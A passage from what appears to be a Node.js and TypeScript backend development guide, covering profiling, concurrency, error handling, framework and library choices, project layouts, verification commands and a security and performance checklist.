node --inspect dist/server.js                             # live profiling via chrome://inspect; listens on 127.0.0.1 only
npx 0x -- node dist/server.js                             # flamegraph as HTML
npx autocannon -c 100 -d 30 http://localhost:3000/orders  # read p99 latency, requests/s and the non-2xx count
```

## Concurrency model

- **One event loop per process** runs all JavaScript. `await` yields to it; synchronous code does not. Parallel CPU needs `worker_threads` (a pool such as `piscina`) or more processes.
- **Races still exist.** No two lines run at once, but anything can run between two `await`s: `if (!cache.has(k)) cache.set(k, await load(k))` loads twice, and read → `await` → write on a database row loses updates. Use S14 for data; share one in-flight promise for memory (`LRUCache.fetch`).
- **Workers** share nothing by default: messages are copied (`structuredClone`), `ArrayBuffer`s can be transferred, `SharedArrayBuffer` + `Atomics` is the only shared memory. Each worker has its own heap and its own module instances (pools, caches).
- **Shutdown:** on `SIGTERM`, `server.close()` (stop accepting), finish in-flight work, then `await pool.end()` / `prisma.$disconnect()` / `worker.close()` (BullMQ); force-exit after a deadline with an `unref()`ed timer.

## Errors and resources

```ts
// BAD: a rejection here has no handler: Node ends the process (default --unhandled-rejections=throw);
// forEach ignores the promises, so the next line runs before anything is saved
audit.record(event);
items.forEach(async (item) => { await save(item); });

// GOOD: awaited, so failures reach the caller; background work gets an explicit catch that logs
async function record(event: AuditEvent, items: Item[]) {
  await saveMany(items);                                        // one bulk write (P6)
  audit.record(event).catch((err: unknown) => log.error({ err }, 'audit write failed'));
}
```

- Throw `Error` subclasses; wrap with `new Error('context', { cause: err })`. In `catch (err)` the value is `unknown`: narrow with `instanceof`.
- Map known errors at the boundary (`ZodError` → 400, jose errors → 401, not found → 404); everything else → 500 with a request id, details only in the log.
- Release in `finally`: `client.release()`, `await handle.close()`, `clearTimeout(timer)`. Use `pipeline()` so streams are destroyed on failure.
- An `EventEmitter` or stream that emits `'error'` with no listener throws and ends the process: attach `.on('error', ...)` to sockets, Redis clients and pools.
- **Memory that only grows:** look for a module-level `Map` or array without a bound, a listener added per request (`MaxListenersExceededWarning`), `setInterval` without `clearInterval`, and closures that keep `req` or a large Buffer. Compare two heap snapshots in DevTools, or start with `--heapsnapshot-near-heap-limit=2`.
- `process.on('uncaughtException')` and `process.on('unhandledRejection')`: log, then `process.exit(1)` and let the supervisor restart. Never resume.

## Frameworks and architecture fit

| Style | Framework | Pick when |
|---|---|---|
| Full-stack MVC | AdonisJS 7 | CRUD-heavy app; ORM (Lucid), validation (VineJS), auth, sessions and migrations come built in. Needs Node ≥ 24. |
| Minimal | Express 5 · Koa 3 · Hono 5 | Express: existing code and the largest middleware ecosystem. Hono: Web-standard `Request` / `Response`, the same app on Node, Bun, Deno and edge workers. |
| High-performance, schema-first | Fastify 5 · Elysia 1 (built for Bun; Node needs `@elysia/node`; 2.0 is a release candidate) | JSON APIs: per-route schemas validate input and compile fast serializers. |
| Structured, DI, Clean-friendly | NestJS 12 | Large team, long-lived product: modules, dependency injection, guards, pipes; fits Clean / Hexagonal and CQRS. |
| Typed RPC | tRPC 11 | TypeScript client and server in one repository, no public API contract needed. |
| Full-stack UI | Next.js 16 · React Router 8 (framework mode) · Nuxt 4 · SvelteKit 3 · Astro 7 | Next.js: React with Server Components. React Router framework mode replaces Remix 2, which is end-of-life. Nuxt: Vue. Astro: content sites with islands. |

**Companions.** Database: Prisma (7 and 8 are different APIs: see below), Drizzle (SQL-shaped, thin; 0.x, 1.0 is a release candidate), Kysely (typed query builder), TypeORM 1, MikroORM 7 (unit of work, suits DDD), Mongoose 9 (MongoDB), Sequelize 6 (existing code only; v7 is still alpha). Validation: zod 4, valibot 1 (smallest bundles), TypeBox 1 (package `typebox`; JSON Schema, native fit for Fastify). Auth: `better-auth` for new projects; Auth.js (`next-auth` 4; v5 still beta) is now maintained by the Better Auth team and its README sends new projects to Better Auth; Passport 0.7 works but its last release was in 2023; the `lucia` package is deprecated — do not add it; `jose` for JWT. Jobs: BullMQ 6 (Redis). HTTP client: built-in `fetch`, `undici` for pools and dispatchers. Logs and traces: `pino` 10, OpenTelemetry. Tests: Vitest 5 or `node:test`, `supertest` or Fastify `app.inject()`, Playwright for end-to-end.

**Switch on / watch out**

- **Prisma ≤ 7** (`schema.prisma` + `@prisma/client`, calls like `prisma.order.findMany`): pin `prisma@7` and `@prisma/client@7` together, because a bare `npm i prisma` installs an 8.x version that does not match the client. Fixes continue for 18 months after 2026-12-22.
- **Prisma 8** (`contract.prisma` + `@prisma/orm-postgres`, calls like `db.orm.public.Order`): a rewrite, first stable release `8.0.1` on 2026-12-22. PostgreSQL is stable; MySQL, MariaDB, SQLite and MongoDB are early access. Read the project's `prisma-8.md` before writing a query.
- **Express 5:** `helmet()`, `express.json({ limit })`, `cors` with an allowlist, `express-rate-limit`, `trust proxy` as a CIDR, the four-argument error middleware registered last, `NODE_ENV=production`. It validates nothing: parse `req.body`, `req.query` and `req.params` with a schema in every handler.
- **Fastify 5:** a schema on every route (`body`, `querystring`, `params`, `response`). Its default Ajv has `removeAdditional: true`, which strips unknown keys only where the schema says `additionalProperties: false`; without that line they pass through. Add `@fastify/helmet`, `@fastify/cors`, `@fastify/rate-limit`, logger `redact`, `setErrorHandler`.
- **NestJS 12:** with class-validator DTOs a global `new ValidationPipe({ whitelist: true, forbidNonWhitelisted: true, transform: true })`; with zod / valibot `@Body({ schema })` plus a global `new StandardSchemaValidationPipe()` (the `schema` option alone validates nothing); a global auth guard with an explicit `@Public()` opt-out (deny by default); `@nestjs/throttler`; response DTOs; keep request-scoped providers off hot paths (they are rebuilt per request).
- **Next.js 16:** every Server Action (`'use server'`) and Route Handler is a public POST endpoint. Inside each one: parse the arguments with a schema, read the session, check ownership. `proxy.ts` (formerly `middleware.ts`) is not the authorization layer. Put `import 'server-only'` in data-access modules and pass DTOs, not rows, to Client Components.

**Layered (Fastify or Express)**

```text
src/
  server.ts              # build the app, register plugins, shared clients, listen, graceful shutdown
  config.ts              # process.env parsed once by a schema
  plugins/               # auth (sets request.user), db, error handler, rate limit
  modules/orders/
    orders.routes.ts     # HTTP only: schemas, auth hook, call the service, return a DTO
    orders.schemas.ts    # body / query / params / response schemas
    orders.service.ts    # business rules, ownership checks, transactions
    orders.repo.ts       # every SQL / ORM call, always scoped by owner or tenant
```

**Clean / Hexagonal (plain TypeScript, or one such tree per NestJS module)**

```text
src/
  domain/                # entities, value objects, domain errors; imports nothing outside domain/
  application/           # use cases and ports (interfaces: OrderRepository, PaymentGateway)
  infrastructure/        # adapters that implement the ports: prisma/, http/, queue/
  interface/http/        # routes or controllers, request schemas, presenters (DTOs)
  main.ts                # composition root: builds adapters and hands them to use cases
```

Dependencies point inward only (`interface` and `infrastructure` → `application` → `domain`). Enforce it with `eslint-plugin-boundaries` or `dependency-cruiser`.

## Verify

Use the project's scripts when they exist; otherwise:

```bash
npx prettier --check .                 # or: npx biome check .
npx eslint .                           # or: npx oxlint --type-aware
npx tsc --noEmit                       # required even when node, tsx or bun runs the .ts files directly
npx vitest run --coverage              # or: node --test   |   bun test
npm audit --audit-level=high           # use the project's package manager (see Orient)
npm audit signatures
```

Passing means: every command exits 0; `tsc` prints nothing; the test summary shows 0 failed; the audit reports no vulnerability at or above `high`. Static security checks: `eslint-plugin-security`, `eslint-plugin-regexp`, `semgrep scan --config auto`, and this skill's `scripts/self_check.py`. Report any command you could not run.

## Checklist

1. Every request body, query, params object and third-party response is parsed by a strict schema with length and range limits; no `as` cast stands in for validation. (S2)
2. No SQL, shell command, regex or HTML is built from request data; raw-query APIs with `Unsafe` or `raw` in the name receive only constants; sort and filter names come from a `const` map checked with `Object.hasOwn`. (S1, S3)
3. No request object is merged, spread or assigned into an entity, config or query; fields are copied by name. (S4, S8)
4. Every query carries the owner or tenant id, and no filter value can be `undefined`. (S8)
5. Every `fetch` has `AbortSignal.timeout`; URLs from outside go through the guarded dispatcher with `redirect: 'manual'` and a byte cap. (S6, P11)
6. Passwords use Argon2id or scrypt; tokens come from `randomBytes`; secrets are compared with `timingSafeEqual`; JWTs are verified with pinned `algorithms`, `issuer` and `audience`. (S7, S9, S10)
7. No secret sits under `NEXT_PUBLIC_`, `VITE_` or `PUBLIC_`; responses are DTOs; logs redact credentials. (S11, S12)
8. Body size, page size, rate limits and regex input length are capped; `trust proxy` is a CIDR, not `true`. (S13)
9. No synchronous `fs`, `crypto`, `zlib` or `child_process` call and no multi-megabyte `JSON.parse` runs in a request path. (P9)
10. No query or network call sits in a loop; fan-out goes through `p-limit` or batches; large data moves through `pipeline()`. (P5, P6, P9)
11. Every promise is awaited or has a `.catch`; `tsc --noEmit`, the type-aware linter, the tests and the audit ran, and their results are in the report. (S16)
